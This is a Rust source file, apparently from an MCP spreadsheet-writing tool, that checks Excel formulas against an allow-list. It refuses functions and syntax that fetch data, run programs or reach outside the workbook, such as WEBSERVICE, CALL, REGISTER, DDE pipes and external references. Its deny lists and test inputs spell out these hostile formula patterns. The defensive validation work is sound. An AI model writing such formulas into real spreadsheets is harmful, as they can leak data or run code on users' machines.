//! What the MCP write tool lets into an Excel file as a formula or a reference.
//!
//! A formula is tokenized (string literals, quoted sheet names, bracketed parts, function names), and it is
//! accepted only if every function it calls is on the allow-list of functions that compute from values (math,
//! statistics, text, date, lookup, logical, financial). Anything that fetches, executes or reaches outside the
//! workbook is refused: `IMAGE`, `WEBSERVICE`, `RTD`, `CALL`, `REGISTER`, `INDIRECT`, `CELL`, `INFO`, cube
//! functions, DDE (`cmd|...`), external workbook references and a `HYPERLINK` to anything but http, https,
//! mailto or a place in the workbook. Defined names, validation lists and print areas take only plain
//! references ([`plain_reference`]).

/// Functions that only compute. Sorted; names without the `_xlfn.` and `_xlws.` prefixes.
const ALLOWED: &[&str] = &[
    "ABS",
    "ACCRINT",
    "ACCRINTM",
    "ACOS",
    "ACOSH",
    "ACOT",
    "ACOTH",
    "ADDRESS",
    "AGGREGATE",
    "AMORDEGRC",
    "AMORLINC",
    "AND",
    "ARABIC",
    "AREAS",
    "ARRAYTOTEXT",
    "ASC",
    "ASIN",
    "ASINH",
    "ATAN",
    "ATAN2",
    "ATANH",
    "AVEDEV",
    "AVERAGE",
    "AVERAGEA",
    "AVERAGEIF",
    "AVERAGEIFS",
    "BAHTTEXT",
    "BASE",
    "BESSELI",
    "BESSELJ",
    "BESSELK",
    "BESSELY",
    "BETA.DIST",
    "BETA.INV",
    "BETADIST",
    "BETAINV",
    "BIN2DEC",
    "BIN2HEX",
    "BIN2OCT",
    "BINOM.DIST",
    "BINOM.DIST.RANGE",
    "BINOM.INV",
    "BINOMDIST",
    "BITAND",
    "BITLSHIFT",
    "BITOR",
    "BITRSHIFT",
    "BITXOR",
    "BYCOL",
    "BYROW",
    "CEILING",
    "CEILING.MATH",
    "CEILING.PRECISE",
    "CHAR",
    "CHIDIST",
    "CHIINV",
    "CHISQ.DIST",
    "CHISQ.DIST.RT",
    "CHISQ.INV",
    "CHISQ.INV.RT",
    "CHISQ.TEST",
    "CHITEST",
    "CHOOSE",
    "CHOOSECOLS",
    "CHOOSEROWS",
    "CLEAN",
    "CODE",
    "COLUMN",
    "COLUMNS",
    "COMBIN",
    "COMBINA",
    "COMPLEX",
    "CONCAT",
    "CONCATENATE",
    "CONFIDENCE",
    "CONFIDENCE.NORM",
    "CONFIDENCE.T",
    "CONVERT",
    "CORREL",
    "COS",
    "COSH",
    "COT",
    "COTH",
    "COUNT",
    "COUNTA",
    "COUNTBLANK",
    "COUNTIF",
    "COUNTIFS",
    "COUPDAYBS",
    "COUPDAYS",
    "COUPDAYSNC",
    "COUPNCD",
    "COUPNUM",
    "COUPPCD",
    "COVAR",
    "COVARIANCE.P",
    "COVARIANCE.S",
    "CRITBINOM",
    "CSC",
    "CSCH",
    "CUMIPMT",
    "CUMPRINC",
    "DATE",
    "DATEDIF",
    "DATEVALUE",
    "DAVERAGE",
    "DAY",
    "DAYS",
    "DAYS360",
    "DB",
    "DBCS",
    "DCOUNT",
    "DCOUNTA",
    "DDB",
    "DEC2BIN",
    "DEC2HEX",
    "DEC2OCT",
    "DECIMAL",
    "DEGREES",
    "DELTA",
    "DEVSQ",
    "DGET",
    "DISC",
    "DMAX",
    "DMIN",
    "DOLLAR",
    "DOLLARDE",
    "DOLLARFR",
    "DPRODUCT",
    "DROP",
    "DSTDEV",
    "DSTDEVP",
    "DSUM",
    "DURATION",
    "DVAR",
    "DVARP",
    "E",
    "EDATE",
    "EFFECT",
    "ENCODEURL",
    "EOMONTH",
    "ERF",
    "ERF.PRECISE",
    "ERFC",
    "ERFC.PRECISE",
    "ERROR.TYPE",
    "EVEN",
    "EXACT",
    "EXP",
    "EXPAND",
    "EXPON.DIST",
    "EXPONDIST",
    "F.DIST",
    "F.DIST.RT",
    "F.INV",
    "F.INV.RT",
    "F.TEST",
    "FACT",
    "FACTDOUBLE",
    "FALSE",
    "FDIST",
    "FILTER",
    "FIND",
    "FINDB",
    "FINV",
    "FISHER",
    "FISHERINV",
    "FIXED",
    "FLOOR",
    "FLOOR.MATH",
    "FLOOR.PRECISE",
    "FORECAST",
    "FORECAST.ETS",
    "FORECAST.LINEAR",
    "FORMULATEXT",
    "FREQUENCY",
    "FTEST",
    "FV",
    "FVSCHEDULE",
    "GAMMA",
    "GAMMA.DIST",
    "GAMMA.INV",
    "GAMMADIST",
    "GAMMAINV",
    "GAMMALN",
    "GAMMALN.PRECISE",
    "GAUSS",
    "GCD",
    "GEOMEAN",
    "GESTEP",
    "GROWTH",
    "HARMEAN",
    "HEX2BIN",
    "HEX2DEC",
    "HEX2OCT",
    "HLOOKUP",
    "HOUR",
    "HSTACK",
    "HYPERLINK",
    "HYPGEOM.DIST",
    "HYPGEOMDIST",
    "IF",
    "IFERROR",
    "IFNA",
    "IFS",
    "IMABS",
    "IMAGINARY",
    "IMARGUMENT",
    "IMCONJUGATE",
    "IMCOS",
    "IMDIV",
    "IMEXP",
    "IMLN",
    "IMLOG10",
    "IMLOG2",
    "IMPOWER",
    "IMPRODUCT",
    "IMREAL",
    "IMSIN",
    "IMSQRT",
    "IMSUB",
    "IMSUM",
    "INDEX",
    "INT",
    "INTERCEPT",
    "INTRATE",
    "IPMT",
    "IRR",
    "ISBLANK",
    "ISERR",
    "ISERROR",
    "ISEVEN",
    "ISFORMULA",
    "ISLOGICAL",
    "ISNA",
    "ISNONTEXT",
    "ISNUMBER",
    "ISODD",
    "ISOMITTED",
    "ISOWEEKNUM",
    "ISPMT",
    "ISREF",
    "ISTEXT",
    "KURT",
    "LAMBDA",
    "LARGE",
    "LCM",
    "LEFT",
    "LEFTB",
    "LEN",
    "LENB",
    "LET",
    "LINEST",
    "LN",
    "LOG",
    "LOG10",
    "LOGEST",
    "LOGINV",
    "LOGNORM.DIST",
    "LOGNORM.INV",
    "LOGNORMDIST",
    "LOOKUP",
    "LOWER",
    "MAKEARRAY",
    "MAP",
    "MATCH",
    "MAX",
    "MAXA",
    "MAXIFS",
    "MDETERM",
    "MDURATION",
    "MEDIAN",
    "MID",
    "MIDB",
    "MIN",
    "MINA",
    "MINIFS",
    "MINUTE",
    "MINVERSE",
    "MIRR",
    "MMULT",
    "MOD",
    "MODE",
    "MODE.MULT",
    "MODE.SNGL",
    "MONTH",
    "MROUND",
    "MULTINOMIAL",
    "MUNIT",
    "N",
    "NA",
    "NEGBINOM.DIST",
    "NEGBINOMDIST",
    "NETWORKDAYS",
    "NETWORKDAYS.INTL",
    "NOMINAL",
    "NORM.DIST",
    "NORM.INV",
    "NORM.S.DIST",
    "NORM.S.INV",
    "NORMDIST",
    "NORMINV",
    "NORMSDIST",
    "NORMSINV",
    "NOT",
    "NOW",
    "NPER",
    "NPV",
    "NUMBERVALUE",
    "OCT2BIN",
    "OCT2DEC",
    "OCT2HEX",
    "ODD",
    "ODDFPRICE",
    "ODDFYIELD",
    "ODDLPRICE",
    "ODDLYIELD",
    "OFFSET",
    "OR",
    "PDURATION",
    "PEARSON",
    "PERCENTILE",
    "PERCENTILE.EXC",
    "PERCENTILE.INC",
    "PERCENTRANK",
    "PERCENTRANK.EXC",
    "PERCENTRANK.INC",
    "PERMUT",
    "PERMUTATIONA",
    "PHI",
    "PI",
    "PMT",
    "POISSON",
    "POISSON.DIST",
    "POWER",
    "PPMT",
    "PRICE",
    "PRICEDISC",
    "PRICEMAT",
    "PROB",
    "PRODUCT",
    "PROPER",
    "PV",
    "QUARTILE",
    "QUARTILE.EXC",
    "QUARTILE.INC",
    "QUOTIENT",
    "RADIANS",
    "RAND",
    "RANDARRAY",
    "RANDBETWEEN",
    "RANK",
    "RANK.AVG",
    "RANK.EQ",
    "RATE",
    "RECEIVED",
    "REDUCE",
    "REPLACE",
    "REPLACEB",
    "REPT",
    "RIGHT",
    "RIGHTB",
    "ROMAN",
    "ROUND",
    "ROUNDDOWN",
    "ROUNDUP",
    "ROW",
    "ROWS",
    "RRI",
    "RSQ",
    "SCAN",
    "SEARCH",
    "SEARCHB",
    "SEC",
    "SECH",
    "SECOND",
    "SEQUENCE",
    "SERIESSUM",
    "SHEET",
    "SHEETS",
    "SIGN",
    "SIN",
    "SINH",
    "SKEW",
    "SKEW.P",
    "SLN",
    "SLOPE",
    "SMALL",
    "SORT",
    "SORTBY",
    "SQRT",
    "SQRTPI",
    "STANDARDIZE",
    "STDEV",
    "STDEV.P",
    "STDEV.S",
    "STDEVA",
    "STDEVP",
    "STDEVPA",
    "STEYX",
    "SUBSTITUTE",
    "SUBTOTAL",
    "SUM",
    "SUMIF",
    "SUMIFS",
    "SUMPRODUCT",
    "SUMSQ",
    "SUMX2MY2",
    "SUMX2PY2",
    "SUMXMY2",
    "SWITCH",
    "SYD",
    "T",
    "T.DIST",
    "T.DIST.2T",
    "T.DIST.RT",
    "T.INV",
    "T.INV.2T",
    "T.TEST",
    "TAKE",
    "TAN",
    "TANH",
    "TBILLEQ",
    "TBILLPRICE",
    "TBILLYIELD",
    "TDIST",
    "TEXT",
    "TEXTAFTER",
    "TEXTBEFORE",
    "TEXTJOIN",
    "TEXTSPLIT",
    "TIME",
    "TIMEVALUE",
    "TINV",
    "TOCOL",
    "TODAY",
    "TOROW",
    "TRANSPOSE",
    "TREND",
    "TRIM",
    "TRIMMEAN",
    "TRUE",
    "TRUNC",
    "TTEST",
    "TYPE",
    "UNICHAR",
    "UNICODE",
    "UNIQUE",
    "UPPER",
    "VALUE",
    "VALUETOTEXT",
    "VAR",
    "VAR.P",
    "VAR.S",
    "VARA",
    "VARP",
    "VARPA",
    "VDB",
    "VLOOKUP",
    "VSTACK",
    "WEEKDAY",
    "WEEKNUM",
    "WEIBULL",
    "WEIBULL.DIST",
    "WORKDAY",
    "WORKDAY.INTL",
    "WRAPCOLS",
    "WRAPROWS",
    "XIRR",
    "XLOOKUP",
    "XMATCH",
    "XNPV",
    "XOR",
    "YEAR",
    "YEARFRAC",
    "YIELD",
    "YIELDDISC",
    "YIELDMAT",
    "Z.TEST",
    "ZTEST",
];

/// Why a formula is refused, or `None` when it only computes.
pub fn formula_problem(
    formula: &str,
    sheets: &[String],
    tables: &[String],
    names: &[String],
) -> Option<String> {
    let f = formula.strip_prefix('=').unwrap_or(formula);
    let c: Vec<char> = f.chars().collect();
    let bound = bound_names(&c);
    let mut i = 0;
    let (mut parens, mut braces) = (0i64, 0i64);
    while i < c.len() {
        let ch = c[i];
        if ch != '"' && ch != '\'' {
            if ch != ' ' && (ch.is_control() || ch.is_whitespace()) {
                return Some("whitespace other than a plain space (tab, line break, no-break space, ...) is not written in formulas".into());
            }
            if !ch.is_ascii() && !ch.is_alphanumeric() {
                return Some(format!(
                    "the character U+{:04X} is not written in a formula outside quotes (only letters and digits of any script are)",
                    ch as u32
                ));
            }
        }
        match ch {
            '"' => {
                let (end, _, closed) = skip_string(&c, i);
                if !closed {
                    return Some("a string literal is not closed (missing \")".into());
                }
                i = end;
            }
            '(' | '{' => {
                if ch == '(' {
                    parens += 1;
                } else {
                    braces += 1;
                }
                i += 1;
            }
            ')' | '}' => {
                if ch == ')' {
                    parens -= 1;
                } else {
                    braces -= 1;
                }
                if parens < 0 || braces < 0 {
                    return Some("a closing parenthesis or brace has no opening one".into());
                }
                i += 1;
            }
            '\'' => {
                let (end, name, closed) = skip_quoted(&c, i);
                if !closed {
                    return Some("a quoted sheet name is not closed (missing ')".into());
                }
                if name.chars().any(|x| "[]\\/:*?".contains(x)) {
                    return Some(format!(
                        "the sheet name '{}' looks like a path or an external workbook; references outside the workbook are not written",
                        name.chars().take(40).collect::<String>()
                    ));
                }
                if c.get(end) == Some(&'!') && !has_sheet(sheets, &name) {
                    return Some(format!(
                        "the sheet \"{}\" is not a sheet of this workbook",
                        name.chars().take(40).collect::<String>()
                    ));
                }
                i = end;
            }
            '[' => {
                if let Some(p) = bracket_problem(&c, i, tables) {
                    return Some(p);
                }
                i = skip_brackets(&c, i).0;
            }
            '|' => {
                return Some(
                    "a `|` is DDE syntax (it runs a program); formulas with it are not written"
                        .into(),
                )
            }
            '\\' => {
                return Some(
                    "a backslash outside quotes is a file path; formulas with it are not written"
                        .into(),
                )
            }
            '/' if c.get(i + 1) == Some(&'/') => {
                return Some(
                    "a URL (//) outside quotes is a reference outside the workbook; not written"
                        .into(),
                )
            }
            '#' => {
                // Error values are one token: #N/A, #DIV/0!, #NAME?, ... The only other `#` outside quotes
                // and brackets is the spill operator after a reference (`A2#`, `F(x)#`); anything else is
                // refused rather than guessed at.
                let rest: String = c[i..].iter().take(15).collect::<String>().to_uppercase();
                if let Some(e) = ERROR_VALUES.iter().find(|e| rest.starts_with(**e)) {
                    i += e.chars().count();
                } else {
                    let after_ref = i > 0 && (c[i - 1].is_alphanumeric() || c[i - 1] == ')');
                    let next_is_name = c
                        .get(i + 1)
                        .is_some_and(|x| x.is_alphanumeric() || *x == '_');
                    if !after_ref || next_is_name {
                        return Some(
                            "a # outside quotes is only written as an error value (#N/A, #REF!, ...) or a spill reference (A2#)"
                                .into(),
                        );
                    }
                    i += 1;
                }
            }
            x if x.is_alphabetic() || x == '_' => {
                let start = i;
                while i < c.len() && (c[i].is_alphanumeric() || "_.".contains(c[i])) {
                    i += 1;
                }
                let name: String = c[start..i].iter().collect();
                let mut j = i;
                while j < c.len() && c[j] == ' ' {
                    j += 1;
                }
                if c.get(j) == Some(&'(') {
                    if let Some(p) = function_problem(&name, &c, j + 1, sheets) {
                        return Some(p);
                    }
                } else if let Some(p) = bare_name_problem(
                    &name,
                    start.checked_sub(1).and_then(|k| c.get(k)).copied(),
                    c.get(i).copied(),
                    sheets,
                    names,
                    &bound,
                ) {
                    // A function named without a call is still called: `MAP(A1:A3, WEBSERVICE)`.
                    return Some(p);
                } else if c.get(i) == Some(&'!')
                    && !(start > 0 && c[start - 1] == '#')
                    && !has_sheet(sheets, &name)
                {
                    return Some(format!(
                        "the sheet \"{name}\" is not a sheet of this workbook"
                    ));
                } else if c.get(i) == Some(&':')
                    && c.get(i + 1) != Some(&':')
                    && !is_cell_part(&name)
                {
                    // `http:`, `file:`, `C:`: a scheme or a drive, not a range such as A1:B2 or Sheet1:Sheet3.
                    let after = c.get(i + 1).copied().unwrap_or(' ');
                    if after == '/' || after == '\\' {
                        return Some("a URL or file path outside quotes is not written".into());
                    }
                }
            }
            _ => i += 1,
        }
    }
    if parens != 0 || braces != 0 {
        return Some("a parenthesis or brace is not closed".into());
    }
    None
}

/// Table parts: `Table[Col]`, `Table[[#Headers],[Col]]`, `[@Col]`, `[#This Row]`. The table must be one of
/// `content`, and the brackets hold only column names (letters, digits, space, `_`, `.`), the special items
/// `#All`, `#Data`, `#Headers`, `#Totals`, `#This Row`, `@`, `,` and `:`; nothing that could be a call, a
/// string or an operator. Anything else starting a `[` is a reference to another workbook.
fn bracket_problem(c: &[char], i: usize, tables: &[String]) -> Option<String> {
    let mut s = i;
    while s > 0 && (c[s - 1].is_alphanumeric() || "_.".contains(c[s - 1])) {
        s -= 1;
    }
    let table: String = c[s..i].iter().collect();
    if table.is_empty() {
        let own = matches!(c.get(i + 1), Some('@' | '#'));
        let chained = i > 0 && matches!(c[i - 1], ']' | ')');
        if !own || chained || tables.is_empty() {
            return Some("a reference to another workbook ([1]Sheet!A1 or [Book.xlsx]Sheet!A1) is not written".into());
        }
    } else if !tables
        .iter()
        .any(|t| t.to_lowercase() == table.to_lowercase())
    {
        return Some(format!(
            "\"{table}[\" is not a table defined in this workbook (define it in `tables`)"
        ));
    }
    let (end, closed) = skip_brackets(c, i);
    if !closed {
        return Some("a bracket [ is not closed".into());
    }
    let inner = &c[i..end];
    let mut k = 0;
    while k < inner.len() {
        match inner[k] {
            '\'' => {
                if !matches!(inner.get(k + 1), Some('[' | ']' | '#' | '\'')) {
                    return Some("inside [ ] a ' may only escape [, ], # or '".into());
                }
                k += 2;
                continue;
            }
            '#' => {
                let rest: String = inner[k + 1..]
                    .iter()
                    .take_while(|x| x.is_alphabetic() || **x == ' ')
                    .collect();
                let item = rest.trim().to_lowercase();
                if !["all", "data", "headers", "totals", "this row"].contains(&item.as_str()) {
                    return Some("a table item must be #All, #Data, #Headers, #Totals or #This Row".into());
                }
            }
            x if x.is_alphanumeric() || " _.@,:[]".contains(x) => {}
            x => {
                return Some(format!(
                    "the character {x:?} inside [ ] is not allowed: only column names and table items are written"
                ))
            }
        }
        k += 1;
    }
    None
}

/// `A1`, `$B$2`, `AB`, `12`: what can stand left of a `:` in a range.
fn is_cell_part(s: &str) -> bool {
    let t = s.trim_start_matches('$');
    let letters = t.chars().take_while(char::is_ascii_alphabetic).count();
    let rest = &t[letters..];
    letters <= 3 && rest.chars().all(|c| c.is_ascii_digit() || c == '$')
}

/// Excel's error values, longest first where one is a prefix of another.
const ERROR_VALUES: &[&str] = &[
    "#GETTING_DATA",
    "#DIV/0!",
    "#VALUE!",
    "#SPILL!",
    "#FIELD!",
    "#BLOCKED!",
    "#CONNECT!",
    "#UNKNOWN!",
    "#BUSY!",
    "#CALC!",
    "#NULL!",
    "#NAME?",
    "#NUM!",
    "#REF!",
    "#N/A",
];

/// The name with Excel's `_xlfn.`, `_xlws.` and `_xlpm.` prefixes removed, upper-cased.
fn bare(name: &str) -> String {
    let mut n = name.to_ascii_uppercase();
    for p in ["_XLFN.", "_XLWS.", "_XLPM."] {
        if let Some(rest) = n.strip_prefix(p) {
            n = rest.to_string();
        }
    }
    n
}

/// A real cell reference such as `A1`, `XFD1048576` (column letters followed by row digits).
fn is_cell_ref(s: &str) -> bool {
    let letters = s.chars().take_while(char::is_ascii_alphabetic).count();
    let digits = s.chars().skip(letters).count();
    (1..=3).contains(&letters) && digits > 0 && s.chars().skip(letters).all(|c| c.is_ascii_digit())
}

/// Names bound by LET (`LET(x, 1, y, 2, x+y)`) and LAMBDA (`LAMBDA(a, b, a*b)`) anywhere in the formula,
/// upper-cased without prefixes. Scope is ignored: a name bound anywhere may be used anywhere, which only
/// matters for names that are not functions, since dangerous names are refused before this list is asked.
fn bound_names(c: &[char]) -> Vec<String> {
    let mut out = Vec::new();
    let mut i = 0;
    while i < c.len() {
        match c[i] {
            '"' => i = skip_string(c, i).0,
            '\'' => i = skip_quoted(c, i).0,
            x if x.is_alphabetic() || x == '_' => {
                let start = i;
                while i < c.len() && (c[i].is_alphanumeric() || "_.".contains(c[i])) {
                    i += 1;
                }
                let n = bare(&c[start..i].iter().collect::<String>());
                if (n == "LET" || n == "LAMBDA") && c.get(i) == Some(&'(') {
                    let args = top_level_args(c, i + 1);
                    let last = args.len().saturating_sub(1);
                    for (k, a) in args.iter().enumerate() {
                        let binds = k < last && (n == "LAMBDA" || k % 2 == 0);
                        let a = a.trim();
                        if binds
                            && !a.is_empty()
                            && a.chars().all(|x| x.is_alphanumeric() || "_.".contains(x))
                        {
                            out.push(bare(a));
                        }
                    }
                }
            }
            _ => i += 1,
        }
    }
    out
}

/// The arguments of a call whose `(` was just before `from`, split at top-level commas.
fn top_level_args(c: &[char], from: usize) -> Vec<String> {
    let mut args = vec![String::new()];
    let mut depth = 0i64;
    let mut i = from;
    while i < c.len() {
        let ch = c[i];
        match ch {
            '"' | '\'' => {
                let end = if ch == '"' {
                    skip_string(c, i).0
                } else {
                    skip_quoted(c, i).0
                };
                if let Some(a) = args.last_mut() {
                    a.extend(c.get(i..end).unwrap_or_default());
                }
                i = end;
                continue;
            }
            '(' | '{' | '[' => depth += 1,
            ')' | '}' | ']' if depth == 0 => break,
            ')' | '}' | ']' => depth -= 1,
            ',' if depth == 0 => {
                args.push(String::new());
                i += 1;
                continue;
            }
            _ => {}
        }
        if let Some(a) = args.last_mut() {
            a.push(ch);
        }
        i += 1;
    }
    args
}

/// A name not followed by `(`. Excel passes a function named this way to MAP, BYROW, SCAN, REDUCE and the
/// like, which then call it, so a bare name is held to an allow-list too: a function that is refused when
/// called (or HYPERLINK, or a CUBE function) is always refused; otherwise the name must be a cell reference
/// or a column/row next to `:` or `$`, TRUE/FALSE, an error value (`#N/A`), a sheet (`Name!`, `Name:Name!`),
/// a table (`Name[`), a LET/LAMBDA name bound in this formula, a defined name of the workbook, or an
/// allowed function.
fn bare_name_problem(
    name: &str,
    prev: Option<char>,
    next: Option<char>,
    sheets: &[String],
    names: &[String],
    bound: &[String],
) -> Option<String> {
    let n = bare(name);
    let refused = |why: &str| Some(format!("the name {name} {why}"));
    if n == "HYPERLINK" || REFUSED_BARE.binary_search(&n.as_str()).is_ok() || n.starts_with("CUBE")
    {
        return refused("is a function that is not written, and naming it without a call still calls it (MAP, BYROW, SCAN, ...)");
    }
    let upper = name.to_ascii_uppercase();
    if upper.starts_with("_XLFN.") || upper.starts_with("_XLWS.") {
        // A function prefix names a function: only an allowed one, by no other route.
        return if ALLOWED.binary_search(&n.as_str()).is_ok() {
            None
        } else {
            refused("is a function that is not on the list of functions this tool writes")
        };
    }
    if upper.starts_with("_XLPM.") {
        // A LAMBDA parameter: only one bound in this formula.
        return if bound.contains(&n) {
            None
        } else {
            refused("is a LAMBDA parameter that this formula does not bind")
        };
    }
    let ok = next == Some('!')
        || next == Some('[')
        || is_cell_ref(name)
        || (is_cell_part(name)
            && (matches!(next, Some(':' | '$')) || matches!(prev, Some(':' | '$'))))
        || n == "TRUE"
        || n == "FALSE"
        || (next == Some(':') && has_sheet(sheets, name))
        || bound.contains(&n)
        || names
            .iter()
            .any(|d| d.to_uppercase() == name.to_uppercase())
        || (ALLOWED.binary_search(&n.as_str()).is_ok());
    if ok {
        None
    } else {
        refused("is not a cell reference, a LET or LAMBDA name, a defined name of this workbook (`names`) or an allowed function")
    }
}

/// Functions refused when called (see `function_problem`), sorted, for the bare-name check.
const REFUSED_BARE: &[&str] = &[
    "ALERT",
    "CALL",
    "CELL",
    "COPILOT",
    "DDE",
    "DETECTLANGUAGE",
    "ECHO",
    "EVALUATE",
    "EXEC",
    "FILTERXML",
    "GETPIVOTDATA",
    "IMAGE",
    "INDIRECT",
    "INFO",
    "PY",
    "REGISTER",
    "REGISTER.ID",
    "RTD",
    "SQL.REQUEST",
    "STOCKHISTORY",
    "TRANSLATE",
    "WEBSERVICE",
];

fn function_problem(name: &str, c: &[char], args: usize, sheets: &[String]) -> Option<String> {
    let mut n = name.to_ascii_uppercase();
    for prefix in ["_XLFN.", "_XLWS.", "_XLPM."] {
        if let Some(rest) = n.strip_prefix(prefix) {
            n = rest.to_string();
            break;
        }
    }
    if n.contains('.') && n.starts_with("_XLFN") {
        return Some(format!("the function {name} is not known to this tool"));
    }
    if ALLOWED.binary_search(&n.as_str()).is_err() {
        let why = match n.as_str() {
            "IMAGE" | "WEBSERVICE" | "FILTERXML" | "RTD" | "STOCKHISTORY" | "COPILOT" | "PY" | "TRANSLATE" | "DETECTLANGUAGE" => {
                "fetches data from outside the workbook"
            }
            "CALL" | "REGISTER" | "REGISTER.ID" | "EXEC" | "SQL.REQUEST" | "DDE" | "EVALUATE" | "ECHO" | "ALERT" => {
                "can run programs or macros"
            }
            "INDIRECT" | "CELL" | "INFO" | "GETPIVOTDATA" => "can reach files or other workbooks, or leak the file location",
            _ if n.starts_with("CUBE") => "reads an external data source",
            _ => "is not on the list of functions this tool writes (only functions that compute from values are)",
        };
        return Some(format!("the function {name} {why}"));
    }
    if n == "HYPERLINK" {
        let mut k = args;
        while c.get(k) == Some(&' ') {
            k += 1;
        }
        if c.get(k) != Some(&'"') {
            return Some("HYPERLINK needs a text literal as its first argument (https://, http://, mailto: or #place)".into());
        }
        let (end, lit, _) = skip_string(c, k);
        let mut after = end;
        while c.get(after) == Some(&' ') {
            after += 1;
        }
        if !matches!(c.get(after), Some(',' | ')')) {
            return Some(
                "the first argument of HYPERLINK must be one text literal (no & or other parts)"
                    .into(),
            );
        }
        let l = lit.trim();
        let lower = l.to_ascii_lowercase();
        let ok = if let Some(place) = l.strip_prefix('#') {
            plain_reference(place, sheets)
        } else if lower.starts_with("mailto:") {
            mailto_ok(l)
        } else {
            (lower.starts_with("http://") || lower.starts_with("https://"))
                && !l.chars().any(|ch| ch.is_control())
        };
        if !ok {
            return Some("HYPERLINK may point only to http://, https://, mailto: (subject, body, cc, bcc only) or #Sheet!A1 of this workbook".into());
        }
    }
    None
}

fn has_sheet(sheets: &[String], name: &str) -> bool {
    let n = name.to_lowercase();
    sheets.iter().any(|s| s.to_lowercase() == n)
}

/// A mailto: link with no parameter but subject, body, cc and bcc (`attach=` would attach a file).
pub fn mailto_ok(u: &str) -> bool {
    let u = u.trim();
    if u.chars().any(|c| c.is_control()) || !u.to_ascii_lowercase().starts_with("mailto:") {
        return false;
    }
    match u.split_once('?') {
        None => true,
        Some((_, q)) => q.split('&').all(|kv| {
            let key = kv.split('=').next().unwrap_or("").to_ascii_lowercase();
            matches!(key.as_str(), "subject" | "body" | "cc" | "bcc")
        }),
    }
}

/// From the opening quote at `i`: the index after the literal, and its text (`""` is a quote).
fn skip_string(c: &[char], i: usize) -> (usize, String, bool) {
    let mut j = i + 1;
    let mut s = String::new();
    while j < c.len() {
        if c[j] == '"' {
            if c.get(j + 1) == Some(&'"') {
                s.push('"');
                j += 2;
                continue;
            }
            return (j + 1, s, true);
        }
        s.push(c[j]);
        j += 1;
    }
    (j, s, false)
}

/// A single-quoted sheet name (`''` is a quote).
fn skip_quoted(c: &[char], i: usize) -> (usize, String, bool) {
    let mut j = i + 1;
    let mut s = String::new();
    while j < c.len() {
        if c[j] == '\'' {
            if c.get(j + 1) == Some(&'\'') {
                s.push('\'');
                j += 2;
                continue;
            }
            return (j + 1, s, true);
        }
        s.push(c[j]);
        j += 1;
    }
    (j, s, false)
}

/// Past the matching `]` of a table part; `'` escapes the next character inside.
fn skip_brackets(c: &[char], i: usize) -> (usize, bool) {
    let mut depth = 0;
    let mut j = i;
    while j < c.len() {
        match c[j] {
            '\'' => j += 1,
            '[' => depth += 1,
            ']' => {
                depth -= 1;
                if depth == 0 {
                    return (j + 1, true);
                }
            }
            _ => {}
        }
        j += 1;
    }
    (j, false)
}

/// A plain reference: an optional sheet of this workbook, then `A1`, `$A$1`, `A1:B2`, `A:A` or `1:3`.
pub fn plain_reference(s: &str, sheets: &[String]) -> bool {
    let s = s.trim();
    let s = s.strip_prefix('=').unwrap_or(s);
    let (sheet, cells) = match s.rfind('!') {
        Some(p) => (Some(&s[..p]), &s[p + 1..]),
        None => (None, s),
    };
    if let Some(name) = sheet {
        let inner = match name.strip_prefix('\'').and_then(|n| n.strip_suffix('\'')) {
            Some(q) => q.replace("''", "'"),
            None => {
                if name.is_empty()
                    || !name
                        .chars()
                        .all(|c| c.is_alphanumeric() || c == '_' || c == '.')
                {
                    return false;
                }
                name.to_string()
            }
        };
        if !has_sheet(sheets, &inner)
            || inner.is_empty()
            || inner.chars().count() > 31
            || inner
                .chars()
                .any(|c| "[]:*?/\\".contains(c) || c.is_control())
        {
            return false;
        }
    }
    let mut parts = cells.split(':');
    let (a, b) = (parts.next().unwrap_or(""), parts.next());
    if parts.next().is_some() {
        return false;
    }
    let one = |p: &str| single(p);
    match b {
        None => one(a) == Part::Cell,
        Some(b) => {
            let (x, y) = (single(a), single(b));
            x != Part::Bad && x == y
        }
    }
}

#[derive(PartialEq, Clone, Copy)]
enum Part {
    Cell,
    Col,
    Row,
    Bad,
}

fn single(p: &str) -> Part {
    let t = p.strip_prefix('$').unwrap_or(p);
    let letters = t.chars().take_while(char::is_ascii_alphabetic).count();
    let rest = &t[letters..];
    let rest = if letters > 0 {
        rest.strip_prefix('$').unwrap_or(rest)
    } else {
        rest
    };
    let digits_ok = !rest.is_empty() && rest.chars().all(|c| c.is_ascii_digit());
    match (letters, rest.is_empty()) {
        (1..=3, true) => Part::Col,
        (1..=3, false) if digits_ok => Part::Cell,
        (0, false) if digits_ok => Part::Row,
        _ => Part::Bad,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn allow_list_is_sorted() {
        assert!(
            ALLOWED.windows(2).all(|w| w[0] < w[1]),
            "binary search needs a sorted list"
        );
    }

    fn sheets() -> Vec<String> {
        [
            "Sheet1",
            "Sheet2",
            "Sheet3",
            "My Sheet",
            "Data",
            "S",
            "It's",
            "الميزانية",
        ]
        .map(String::from)
        .to_vec()
    }

    fn formula_problem(f: &str) -> Option<String> {
        super::formula_problem(
            f,
            &sheets(),
            &["Sales".to_string(), "Table1".to_string()],
            &["TaxRate".to_string()],
        )
    }

    fn plain_reference(f: &str) -> bool {
        super::plain_reference(f, &sheets())
    }

    #[test]
    fn functions_named_without_a_call_are_checked() {
        for f in [
            "MAP(A1:A3,WEBSERVICE)",
            "_xlfn.MAP(A1:A3,_xlfn.WEBSERVICE)",
            "BYROW(A1:B3,webservice)",
            "SCAN(0,A1:A3,IMAGE)",
            "REDUCE(0,A1:A3,INDIRECT)",
            "MAKEARRAY(2,2,CALL)",
            "MAP(A1:A3, HYPERLINK)",
            "MAP(A1:A3,_xlfn.NOTAFUNCTION)",
            "MAP(A1:A3,CUBEVALUE)",
            "LET(f,WEBSERVICE,f(\"http://x\"))",
            "MAP(A1:A3,REGISTER.ID)",
            // Three-letter functions look like column names.
            "MAP(A1:A3,RTD)",
            "MAP(A1:A3,DDE)",
            "MAP(A1:A3,PY)",
            "MAP(A1:A3,rtd)",
            // Unknown bare names are refused: they could be functions not on the list.
            "MAP(A1:A3,SOMEFUTUREFN)",
            "MAP(A1:A3,UnknownName)",
            // Prefixed names only as allowed functions or bound parameters, by no other route.
            "LET(_xlfn.WEBSERVICE,1,MAP(A1:A3,_xlfn.WEBSERVICE))",
            "MAP(A1:A3,_xlfn.FUTUREFN)",
            "MAP(A1:A3,_xlws.NOPE)",
            "MAP(A1:A3,_xlpm.unbound)",
            // A stray # does not excuse the name after it.
            "MAP(A1:A3,#WEBSERVICE)",
            "MAP(A1:A3,#SOMEFN)",
            "#x",
        ] {
            assert!(formula_problem(f).is_some(), "{f} should be refused");
        }
